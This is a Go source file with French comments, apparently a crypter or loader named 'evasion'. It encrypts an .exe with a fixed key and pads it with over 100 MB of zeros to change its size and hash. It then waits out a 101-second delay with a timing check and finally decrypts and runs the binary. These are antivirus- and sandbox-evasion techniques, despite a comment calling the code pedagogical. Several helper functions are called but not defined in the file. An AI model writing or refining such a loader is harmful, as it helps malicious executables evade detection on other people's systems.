package main

import (
	"fmt"
	"os"
	"os/exec"
	"strings"
	"time"
)

// TODO: adapte ces constantes si besoin
const (
	DefaultKey = "maCleSimple" // pour tests pédagogiques uniquement
)

func main() {
	// 1) parser les arguments
	args := os.Args[1:]

	if len(args) != 1 {
		fmt.Println("Usage: evasion [path_to_file]")
		os.Exit(1)
	}

	if !strings.HasSuffix(strings.TrimSpace(args[0]), ".exe") {
		fmt.Println("Le fichier doit être un .exe")
		os.Exit(1)
	}

	enc := strings.TrimSuffix(args[0], ".exe") + ".enc"
	dec := strings.TrimSuffix(args[0], ".exe") + ".dec.exe"
	// encryptage: on donne comme argument le fichier .exe, on crée un fichier .enc de sortie
	// pour l'encryptage et on passe truncate=0 pour écrire tout le fichier.
	fmt.Printf("Encryptage de %s\n", args[0])
	enc_dec(args[0], enc, DefaultKey, 0)

	ogsize := getFileSize(args[0])
	encsize := getFileSize(enc)

	//incremente le fichier enc de 1 Mo
	err := appendZeros(enc, 101*1024*1024)
	if err != nil {
		fmt.Printf("Erreur lors de l'incrémentation du fichier %s: %v\n", enc, err)
		os.Exit(1)
	}
	//afficher la taille avant et après incrémentation
	afterincsize := getFileSize(enc)
	fmt.Printf("Taille de %s avant incrémentation: %d octets\n", enc, encsize)
	fmt.Printf("Taille de %s après incrémentation: %d octets\n", enc, afterincsize)
	//mise a jour du hash apres incrémentation
	printFileHash(enc, "hash: "+enc)
	println()

	// ajouter l'incrément demandé (compteur jusqu'à 100001) et écrire sa valeur en footer
	counter := incrementCounter()
	if err := appendInt64ToFile(enc, counter); err != nil {
		fmt.Printf("Erreur ajout footer compteur au fichier %s: %v\n", enc, err)
		os.Exit(1)
	}
	// Lire et afficher le footer pour vérification (audit)
	if v, err := readInt64Footer(enc); err == nil {
		fmt.Printf("Footer compteur ajouté (valeur lue) : %d\n", v)
	} else {
		fmt.Printf("Impossible de lire le footer: %v\n", err)
	}
	//afficher la taille après ajout footer
	finalsize := getFileSize(enc)
	fmt.Printf("Taille de %s après ajout footer compteur: %d octets\n", enc, finalsize)
	//mise a jour du hash apres ajout footer
	printFileHash(enc, "hash: "+enc)
	println()

	// Avant de déchiffrer/exécuter : afficher un compte à rebours de 101s
	start := time.Now()
	fmt.Println("Début du timer 101s...")
	for i := 101; i > 0; i-- {
		fmt.Printf("\rTemps restant: %3d s", i)
		time.Sleep(1 * time.Second)
	}
	fmt.Println("\rTemps écoulé.                       ")
	println()
	if time.Since(start) < 101*time.Second {
		fmt.Println("101 secondes n'ont pas été observées (vérification monotone échouée). Abandon.")
		os.Exit(1)
	}

	// decryptage: on passe truncate=ogsize pour n'écrire que la taille originale
	// (on ignore ainsi l'incrément ajouté à la fin du .enc)
	fmt.Printf("Décryptage de %s", enc)
	println()
	enc_dec(enc, dec, DefaultKey, ogsize)

	// exécuter le binaire déchiffré
	cmd := exec.Command("./" + dec)
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	if err := cmd.Run(); err != nil {
		fmt.Printf("Erreur lors de l'exécution du binaire %s: %v\n", dec, err)
	}

}

func getFileSize(file string) int {
	fi, err := os.Stat(file)
	if err != nil {
		fmt.Printf("Erreur lors de la récupération de la taille du fichier %s: %v\n", file, err)
		return 0
	}
	return int(fi.Size())
}
